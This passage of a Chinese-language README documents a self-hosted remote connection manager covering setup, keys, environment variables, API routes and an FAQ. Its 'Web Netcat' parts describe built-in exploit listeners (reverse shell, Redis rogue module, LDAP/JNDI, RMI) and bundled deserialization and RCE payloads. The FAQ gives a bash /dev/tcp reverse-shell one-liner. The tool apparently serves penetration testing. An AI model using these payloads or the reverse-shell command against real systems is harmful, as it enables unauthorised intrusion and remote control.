| `${HOME}/.ssh:/host-ssh:ro` | 只读挂载宿主机 SSH 目录，启动时自动导入私钥 |
| `./data/rdp-drive:/tmp/rcm-drive` | 两个容器共用，RDP 共享盘落地目录（浏览器显示下载的文件都在这） |
| `PORT=8080` | 容器内监听端口 |
| `GUACD_ADDR=guacd:4822` | RDP / Telnet 使用的 guacd 地址 |
| `NETCAT_PUBLIC_HOST` | Web Netcat 种子监听里 LDAP `javaCodeBase` 的对外主机，取自 `.env`（默认 `127.0.0.1`，打靶时改成目标机能访问的 IP） |
| `8888 / 6379 / 1389 / 8090 / 1099` | 内置 exp 监听：反弹 shell / Redis Rogue / LDAP-JNDI / JNDI CodeBase / RMI，换端口时两边同步改 |
| `9000-9010` | Web Netcat 通用监听区间，自己新建的监听只有落在这个区间（或照样补映射）才能从宿主机访问 |
| `4433` | 云隧道回连 Shell 的本机监听端口，需与 `data/rsh.json` 一致 |
| `host.docker.internal:host-gateway` | 让容器能访问宿主机上的虚拟机 / 端口转发 |

改端口只需改 compose 里的 `"8088:8080"` 左侧，例如 `"9090:8080"`。

### 2. 独立运行（Windows / macOS / Linux，免 Docker）

到 [Releases](https://github.com/hktalent/remote-connect-manager/releases) 下载对应平台的包，解压后在**同一个目录**里运行（配置、密钥、截图默认写在当前目录的 `data/`）：

**macOS / Linux**

```bash
tar -xzf remote-connect-manager_<版本>_<平台>_<架构>.tar.gz
chmod +x remote-connect-manager
./remote-connect-manager              # 默认 :8080
PORT=9090 ./remote-connect-manager    # 换端口
```

> macOS 首次运行若提示「无法验证开发者」，右键 → 打开，或执行 `xattr -d com.apple.quarantine ./remote-connect-manager`。

**Windows**

```powershell
# 解压 zip 后，在解压目录打开 PowerShell
.\remote-connect-manager.exe
# 换端口
$env:PORT=9090; .\remote-connect-manager.exe
```

打开 <http://127.0.0.1:8080> 即可使用。

独立运行的注意事项：

- **数据目录跟随工作目录**：`data/users.json`、`data/workspaces/`（连接、密钥、截图、脚本）都相对于启动时的当前目录。建议在固定目录里启动（Windows 快捷方式需设置「起始位置」），迁移时拷 `data/` 即可。
- **密钥来源**：会自动扫描 `$HOME/.ssh`（Windows 为 `C:\Users\<你>\.ssh`）；想扫描其它目录用 `SSH_SCAN_DIR` 指定。
- **RDP 依赖 guacd**：SSH / VNC 开箱可用，RDP 需要本机或局域网内有 `guacd`：

```bash
docker run -d --name guacd -p 4822:4822 guacamole/guacd:1.5.5   # 只需这一个容器
GUACD_ADDR=127.0.0.1:4822 ./remote-connect-manager
```

- **生产环境**建议关闭 Gin 调试输出：`GIN_MODE=release ./remote-connect-manager`。
- 版本号来自编译期注入，启动日志第一行会打印（如 `remote-connect-manager v1.0.0`）。

### 3. 配置一条连接

1. 点右上角「+ 新建连接」，选择类型（SSH / VNC / RDP / Telnet），填主机、端口、用户名。
2. SSH 选「密钥」认证并挑一把密钥；私钥带口令的话在密码栏填口令。VNC / RDP / Telnet 直接填密码。
3. 保存后点击卡片即可连接。终端里正常操作，窗口大小变化会同步到远端。
4. 想切回卡片视图点 `↘`（会话不中断），想结束会话点 `✕`（关闭后卡片背景自动更新为该会话最后一屏）。

### 4. 密钥

点右上角「密钥管理」：

- 「扫描 ~/.ssh」重新扫描并导入新密钥；
- 「生成新密钥」按名称生成一对新密钥；
- 每个密钥可「复制公钥」（粘到目标机器 `~/.ssh/authorized_keys`）、「编辑」（改名 / 改内容）、「删除」。

密钥文件实际存放在 `data/workspaces/<帐号ID>/keys/`，来源目录可通过环境变量 `SSH_SCAN_DIR` 指定（默认依次尝试 `/host-ssh`、`$HOME/.ssh`）。

## 环境变量

| 变量 | 默认值 | 说明 |
| --- | --- | --- |
| `PORT` | `8080` | HTTP 监听端口 |
| `GUACD_ADDR` | `127.0.0.1:4822` | guacd 地址，RDP 使用 |
| `SSH_SCAN_DIR` | `/host-ssh` → `$HOME/.ssh` | 密钥扫描目录 |
| `NETCAT_PUBLIC_HOST` | `127.0.0.1` | Web Netcat 生成 LDAP `javaCodeBase` 用的对外地址（目标机能访问到的本机 IP） |
| `NETCAT_PAYLOAD_SEED` | 可执行文件旁的 `payloads/` | 内置 payload 的种子目录，首次启动复制到 `data/netcat-payloads/`（已存在不覆盖） |

## 配置说明

### 数据目录

所有运行时数据都在启动目录的 `data/` 下（Docker 部署时对应容器内 `/app/data`）。多帐号的数据按工作区隔离：

```
data/
├── users.json                  # 帐号库（PBKDF2 哈希，无明文密码）
├── workspaces/                 # 每个帐号一个工作区
│   └── <帐号ID>/
│       ├── connections.db      # 连接配置，JSON 数组（不是 SQLite）
│       ├── keys/               # 密钥库：私钥 / 公钥 / .manifest.json
│       ├── scripts.json        # 应急排查脚本（内置 + 自定义）
│       └── screenshots/        # 卡片背景图：<连接ID>_<纳秒>.jpg|png（每连接只留最新一张）
├── cwd.json                    # 各 SSH 会话最后一次目录（按连接 ID）
├── netcat.json                 # Web Netcat 监听配置（端口、模式、规则、自动命令集）
├── netcat-payloads/            # 规则 / CodeBase 引用的 payload（启动时从仓库 payloads/ 自动灌入）
└── rsh.json                    # 云回连配置（cloudflared / GitHub 建仓参数）
```

`netcat.json` / `netcat-payloads/` / `rsh.json` 属于进程级共享服务，所有帐号共用，不按工作区拆分。

项目根 `payloads/` 是随镜像发布的载荷源（`exp.so`、`Exploit.class`、`spark-rce.jar`、`cc1/cc6/cc9/cb1` 等），见「内置 Exp Payload」。


### 连接配置（`data/workspaces/<帐号ID>/connections.db`）

每次请求都会重新读取该文件，因此**直接编辑 JSON 也能生效**（改完刷新页面即可，无需重启）。格式：

```json
[
  {
    "id": "0b6f3c1e-9a2d-4b7c-8f10-3d1a2b3c4d5e",
    "name": "戴尔kali",
    "type": "ssh",
    "host": "192.168.0.121",
    "port": 22,
    "username": "root",
    "auth_type": "key",
    "key_name": "id_ed25519",
    "width": 0,
    "height": 0,
    "screenshot": "/screenshots/0b6f...jpg",
    "created_at": "2026-11-16T13:37:00+08:00",
    "updated_at": "2026-11-16T13:37:00+08:00",
    "last_connect": "2026-11-16T21:56:51+08:00"
  }
]
```

| 字段 | 说明 |
| --- | --- |
| `id` | UUID，新建时自动生成 |
| `name` | 卡片显示名 |
| `type` | `ssh` / `vnc` / `rdp` / `telnet` |
| `host` / `port` | 目标地址；RDP 默认 3389，VNC 5900，SSH 22，Telnet 23 |
| `username` | 登录用户（VNC 可留空） |
| `auth_type` | `key` 或 `password`（SSH 生效） |
| `key_name` | 引用同工作区 `keys/` 下的密钥名；私钥带口令时口令填在 `password` |
| `password` | VNC / RDP / Telnet 密码，或 SSH 密钥口令 |
| `width` / `height` / `security` | RDP / VNC 画面参数，缺省由服务端决定（1280×720、`any`） |
| `color_depth` | RDP 色深：`24`（默认）/ `16`（推荐，省带宽）/ `8`（极速），分辨率不变只降颜色精度 |
| `vnc_quality` | VNC 画质：`high` / `medium`（默认）/ `low`，映射 noVNC 的 `qualityLevel` 与 `compressionLevel` |
| `screenshot` | 卡片背景图地址，由程序自动写入，不要手填 |

> `data/workspaces/<帐号ID>/connections.db` 里可能含明文密码，请当作敏感文件保护（Docker 部署时它落在宿主机 `./data`）。

### 密钥文件

- 密钥名必须能通过文件名安全校验（字母、数字、`_`、`-`、`.`），改名会同步更新所有引用它的连接。
- 从 `~/.ssh` 扫描时：能解析的私钥会推导公钥；加密私钥（`-----BEGIN ... ENCRYPTED-----`）也会导入并标记「加密」，连接时用口令解锁；同名不同内容会加 `_<sha256前6位>` 后缀，不会覆盖已有密钥。
- `.pub` 文件、`config`、`known_hosts*`、`authorized_keys*` 会被跳过。

### 端口与运行参数

| 变量 | 默认 | 说明 |
| --- | --- | --- |
| `PORT` | `8080` | 监听端口（Docker compose 里映射为宿主机 `8088`） |
| `RCM_UPDATE_REPO` | `hktalent/remote-connect-manager` | 桌面版自动升级检查用的 GitHub 仓库 |
| `RCM_RESTART_CMD` | – | 升级脚本用它替代默认的自我重启（如 `systemctl --user restart rcm`） |
| `RCM_NO_RELAUNCH` | – | 设为 `1` 时只替换文件，由服务管理器重启（systemd 会被自动识别） |
| `RCM_IN_CONTAINER` | 自动识别 | 手动指定容器模式（`1` / `0`），用于检测不到 `/.dockerenv` 或 `/proc` 的环境 |
| `GUACD_ADDR` | `127.0.0.1:4822` | RDP / Telnet 使用的 guacd 地址 |
| `TUNNEL_PORT_BASE` | `20000` | SSH 端口转发可用区间起点 |
| `TUNNEL_PORT_MAX` | `20010` | SSH 端口转发可用区间终点（compose 已映射该区间） |
| `RCM_DRIVE_PATH` | `/tmp/rcm-drive` | RDP 共享盘目录（同时作为 guacd 的 `drive-path` 与本地下载源） |
| `SSH_SCAN_DIR` | `/host-ssh` → `$HOME/.ssh` | 启动时扫描导入密钥的目录 |
| `NETCAT_PUBLIC_HOST` | `127.0.0.1` | LDAP 种子监听里 `javaCodeBase` 的主机部分（`http://<HOST>:8090/`），容器里要设成目标机能访问到的宿主机 IP |
| `NETCAT_PAYLOAD_SEED` | 可执行文件旁的 `payloads/` | 内置 exp 载荷的种子目录，启动时复制进 `data/netcat-payloads/` |
| `GIN_MODE` | `debug` | 设为 `release` 关闭调试日志 |

> Web Netcat 的监听端口由每个监听自己配置（1-65535），与 `PORT` 无关；Docker 部署时需要在 compose 里把这些端口映射到宿主机，否则外部连不进来。

## API 一览

除 `/api/auth/*` 外的所有 `/api/*` 与全部 `/ws/*` 都要求登录（会话 Cookie `rcm_session`，也支持 `Authorization: Bearer <token>`），数据按当前帐号的工作区隔离。

| 方法 | 路径 | 说明 |
| --- | --- | --- |
| GET | `/api/auth/status` | 登录状态（`setup_required` / `authenticated` / `user`） |
| POST | `/api/auth/setup` | 首次创建管理员帐号（仅无帐号时可用，成功后自动登录） |
| POST | `/api/auth/login`、`/api/auth/logout` | 登录 / 退出 |
| POST | `/api/auth/password` | 修改自己的密码（`old_password` / `new_password`） |
| GET/POST | `/api/users` | 管理员：帐号列表 / 新增（`username`、`password`、`role`、`share`） |
| PUT/DELETE | `/api/users/:id` | 管理员：停用启用 / 重置密码 / 切换共享工作区 / 删除 |
| GET | `/api/connections` | 连接列表（不含密码 / 私钥） |
| GET/POST | `/api/connections`、`/api/connections/:id` | 查询 / 新建 / 修改 / 删除配置 |
| GET/POST | `/api/connections/:id/screenshot` | 取截图地址 / 上传截图（`{"data":"data:image/jpeg;base64,..."}`，响应里还带生效的 `keep`） |
| GET | `/api/connections/:id/screenshots` | 该连接的历史截图（新→旧，`{"screenshots":[…],"keep":30}`） |
| GET | `/api/screenshots` | 一次拿到整个工作区所有连接的历史截图（`{"items":{连接ID:[…]},"keep":30}`），卡片墙只发一次请求 |
| GET/PUT | `/api/settings` | 工作区设置：`screenshot_keep`（0–200，`0` 表示不保留截图；保存时立刻裁剪已有文件） |
| GET | `/api/version` | 运行版本、模式（`desktop` / `server`）、系统架构与升级仓库 |
| GET | `/api/update` | 最新 Release 与当前版本比较（缓存 6 小时，`?force=1` 跳过缓存）；返回 `has_update`、`latest`、`notes`、`asset`、`installable` |
| GET/POST | `/api/update/download` | 下载本平台安装包（桌面版 `.app`，或独立运行的命令行版二进制；容器内返回 400） |
| GET | `/api/update/status` | 下载进度 `{state, percent, bytes, total, verified}` 与安装日志尾部 |
| POST | `/api/update/apply` | 生成替换脚本、拉起并退出，让新版本接管（桌面模式） |
| POST | `/api/update/retry` | 下载 / 安装失败后重置为 `idle` |
| GET | `/api/keys`、`/api/keys/:name`、`/api/keys/:name/public` | 密钥列表 / 私钥详情 / 公钥 |
| POST | `/api/keys/generate`、`/api/keys/import`、`/api/keys/scan` | 生成 / 导入 / 扫描密钥 |
| PUT/DELETE | `/api/keys/:name` | 编辑（含改名）/ 删除密钥 |
| GET | `/api/readme` | 项目 README（「关于」弹窗渲染用） |
| GET | `/api/sftp/:id/list?path=` | 列出远端目录 |
| GET | `/api/sftp/:id/download?path=` | 下载远端文件 |
| POST | `/api/sftp/:id/upload` | 上传文件（multipart：`file` + `path`，可选 `rel` 为相对 `path` 的目标路径，用于文件夹上传，父目录自动创建） |
| POST | `/api/sftp/:id/mkdir`、`/api/sftp/:id/remove` | 新建目录 / 删除（支持批量：`{"paths":[{"path":"/a","dir":false},…]}`，返回 `removed` / `failed`，仍兼容旧的单个 `path`） |
| GET | `/api/ssh/:id/cwd` | 该 SSH 会话的 shell 当前目录（`{"cwd":"…","known":true}`，SFTP 面板据此定位）。来源优先级：提示符里的目录 > `cd` 跟踪 > 远端 `pwd` 校正 |
| GET/POST | `/api/tunnels` | 隧道列表 / 新建（`connection_id`、`remote_host`、`remote_port`） |
| DELETE | `/api/tunnels/:id` | 关闭隧道 |
| GET | `/api/rdp-drive/list?path=` | 列出 RDP 共享盘（guacd `drive-path`）目录 |
| GET | `/api/rdp-drive/download?path=` | 下载共享盘文件（支持 Range） |
| GET/POST | `/api/netcat/listeners` | 网络监听列表（含运行状态、统计数据）/ 新建监听 |
| PUT/DELETE | `/api/netcat/listeners/:id` | 修改（运行中会重启生效）/ 删除监听 |
| POST | `/api/netcat/listeners/:id/start`、`/stop` | 启停监听 |
| GET | `/api/netcat/listeners/:id/sessions`、`/events` | 该监听的会话列表 / 事件流水 |
| GET/DELETE | `/api/netcat/sessions`、`/api/netcat/sessions/:id` | 全部会话 / 断开指定会话 |
| POST | `/api/netcat/sessions/:id/exec` | 在会话里执行命令（`{"cmd":"id"}`） |
| GET/POST/DELETE | `/api/netcat/payloads`、`/api/netcat/payloads/:name` | 列出 / 上传（multipart `file`）/ 删除 payload 文件 |
| GET/POST | `/api/scripts` | 应急排查脚本列表 / 新建 |
| GET/PUT/DELETE | `/api/scripts/:id` | 读取 / 修改 / 删除脚本（内置脚本不可删除） |
| POST | `/api/scripts/:id/reset` | 内置脚本恢复默认内容 |
| POST | `/api/scripts/:id/run` | 在指定 SSH 连接上执行脚本（`{"connection_id":"…","arg":"/var/www"}`），返回输出、退出码与耗时 |
| WS | `/ws/ssh/:id?cwd=…`、`/ws/vnc/:id`、`/ws/guacamole/:id`、`/ws/telnet/:id` | SSH / VNC / RDP / Telnet 会话通道；SSH 的 `cwd` 参数已废弃（保留兼容但忽略：不会再据此 exec/注入任何命令） |
| WS | `/ws/netcat/:sessionId` | 把浏览器终端挂到某条 nc 会话（先回放历史，再双向透传） |

## 常见问题

**RDP 连不上 / 报 guacd 相关错误**：确认 `rcm-guacd` 容器在运行（`docker ps`），且 `GUACD_ADDR` 指向正确；非 Docker 部署需自行启动 `guacd`。

**RDP 卡顿 / 画面延迟**：编辑该连接，把「画质」调成 16 位或 8 位（分辨率不变），保存后**重连**生效；如果仍然卡，再考虑降低 `width`/`height` 或改善链路。默认已优先使用 WebP/JPEG 有损编码。

**VNC 卡顿**：编辑该连接，把「画质」调成「流畅」（颜色精度下降、压缩加强），重连生效。

**RDP 上传的文件在哪**：点会话工具栏的「⇪」选择文件，文件进入远端共享盘 `rcm`——Windows 在 `\\tsclient\rcm`，xrdp 在 `~/thinclient_drives/rcm`。反向下载在会话工具栏的「🖴」面板里，看到的就是同一个共享盘。

**远端复制的文本没进本地剪贴板**：HTTPS 下用 `navigator.clipboard`，HTTP 下自动降级为 `execCommand('copy')`；部分浏览器会拦截后台写入，点一下页面再复制一次即可。

**Telnet 安全性**：Telnet 无加密，账号密码明文传输，只建议在可信内网或 SSH 隧道内使用。

**隧道端口访问不到**：确认宿主机端口已映射（`docker port remote-connect-manager` 应包含 20000-20010），并检查目标端口在远端是否监听（如 `ss -lntp`）；隧道只转发 TCP。

**SSH 连上后过一会自己断开**：先看状态灯是否变红。服务端已内置 30 秒 keepalive；若仍断开，通常是目标机 `sshd` 的 `ClientAliveInterval`/`ClientAliveCountMax` 太小、或中间有设备做空闲清理（有些云 NAT 60 秒即回收），可在目标机 `/etc/ssh/sshd_config` 里加大 `ClientAliveInterval 60`、`ClientAliveCountMax 6`。断开后点工具栏 **↻** 重连即可，不需要重新建连接。

**SFTP 面板打不开或报权限错误**：SFTP 用的是连接配置里的同一账号与密钥；确认该账号有目标目录权限，且远端 sshd 未禁用 sftp 子系统（`Subsystem sftp ...`）。

**SFTP 打开后不是我 shell 里的那个目录**：先看你的提示符里是否带路径（`[/home/kali]`、`[~/work]` 都能识别）；提示符不带路径时才回退到输入里的 `cd` 跟踪，此时 `pushd`、`tmux`/`screen` 内切换、脚本里 `cd` 无法推断，会落到家目录或最近的父目录——直接在路径栏输入目标路径即可。多标签页同时连同一台机器时以最后一次 `cd`/提示符为准。

**「同步到本地」没反应 / 文件拖不出去**：两者依赖 Chromium 专有 API（File System Access、`DownloadURL`），Firefox 与 Safari 不支持，且页面必须通过 HTTPS 或 localhost 打开。拖出一次只能带一个文件，文件夹请用「同步到本地」。

**按 `Cmd+V` 粘贴没反应**：确认焦点在会话窗口内（点一下终端画面），且浏览器加载的是带版本号的最新前端；若仍无反应，强制刷新（`Cmd+Shift+R`）清掉旧缓存。配置弹窗里的输入框仍使用浏览器默认粘贴。

**终端里选中文本按 `Cmd+C` 复制不出来**：先确认文本确实被选中（有高亮）。快捷键为 macOS `Cmd+C`、Windows / Linux `Ctrl+Shift+C`；`Ctrl+C` 仍用于发送 SIGINT，不会复制。canvas 渲染的选区不是 DOM 选区，所以由前端接管写入剪贴板。

**能不能在远端复制文件后，到本地 Finder / 资源管理器里直接粘贴？**：不能。浏览器 Clipboard API 只允许写入文本和图片，无法把任意文件或文件夹放进系统剪贴板。请用文件面板的「拖出下载」或「同步到本地」。

**列表里没有我的密钥**：确认 `~/.ssh` 已只读挂载进容器，或在「密钥管理」里点「扫描 ~/.ssh」；加密私钥也能导入，但连接时需填口令。

**卡片背景一直是图标**：说明还没有成功截图，先完整连一次会话（会话中会每 10 秒更新，关闭时会立即更新）。

**端口冲突**：改 `docker-compose.yml` 中 `"8088:8080"` 的宿主机侧端口后 `docker compose up -d`。

**Web Netcat 监听显示「运行中」但外部连不进来**：Docker 部署时端口必须在 `docker-compose.yml` 的 `ports:` 里映射过（默认只有 `8888 / 6379 / 1389 / 8090 / 1099` 和 `9000-9010`），新监听换了别的端口要补一行映射；容器内 `bind` 应为 `0.0.0.0`（填 `127.0.0.1` 只有容器自己能连）。

**规则不触发 / 只触发一次**：确认规则勾了启用、`pattern` 与实际字节一致（Redis 客户端可能发大写、或带 `\r\n`，用 `hex` 或 `ignore_case` 更稳）；命中后匹配窗口会清空，同一段数据不会重复触发，`send_times` 设成 `0` 才是不限次数。

**LDAP / JNDI 注入后目标没回连**：`javaCodeBase` 里的主机不能是 `127.0.0.1`（那是目标机自己），要在 `.env` 里把 `NETCAT_PUBLIC_HOST` 设成目标机能访问到的服务端 IP，`docker compose up -d` 重建生效；同时确认对应的 `http` 监听已启动且 payload 文件确实在 `data/netcat-payloads/`。

**Redis 模块加载失败**：`exp.so` 是 x86-64 Linux ELF，目标架构不符会报 `Module load failed`；投递时规则要选 `wrap: bulk`，否则模块内容不会被当成 RDB/模块数据写入。

**反弹 shell 里终端没反应**：先用 `bash -c 'bash -i >& /dev/tcp/<IP>/<端口> 0>&1'` 验证通路，再检查是否被 `max_conns` 或自动命令集的 `wait_for` 超时卡住（`wait_for` 默认最多等 10 s，超时后也会发送）。

## 说明

本项目面向内网 / 自用场景，默认没有账号体系与 TLS。若要暴露到公网，请自行在反向代理层加认证与 HTTPS。

## License

MIT
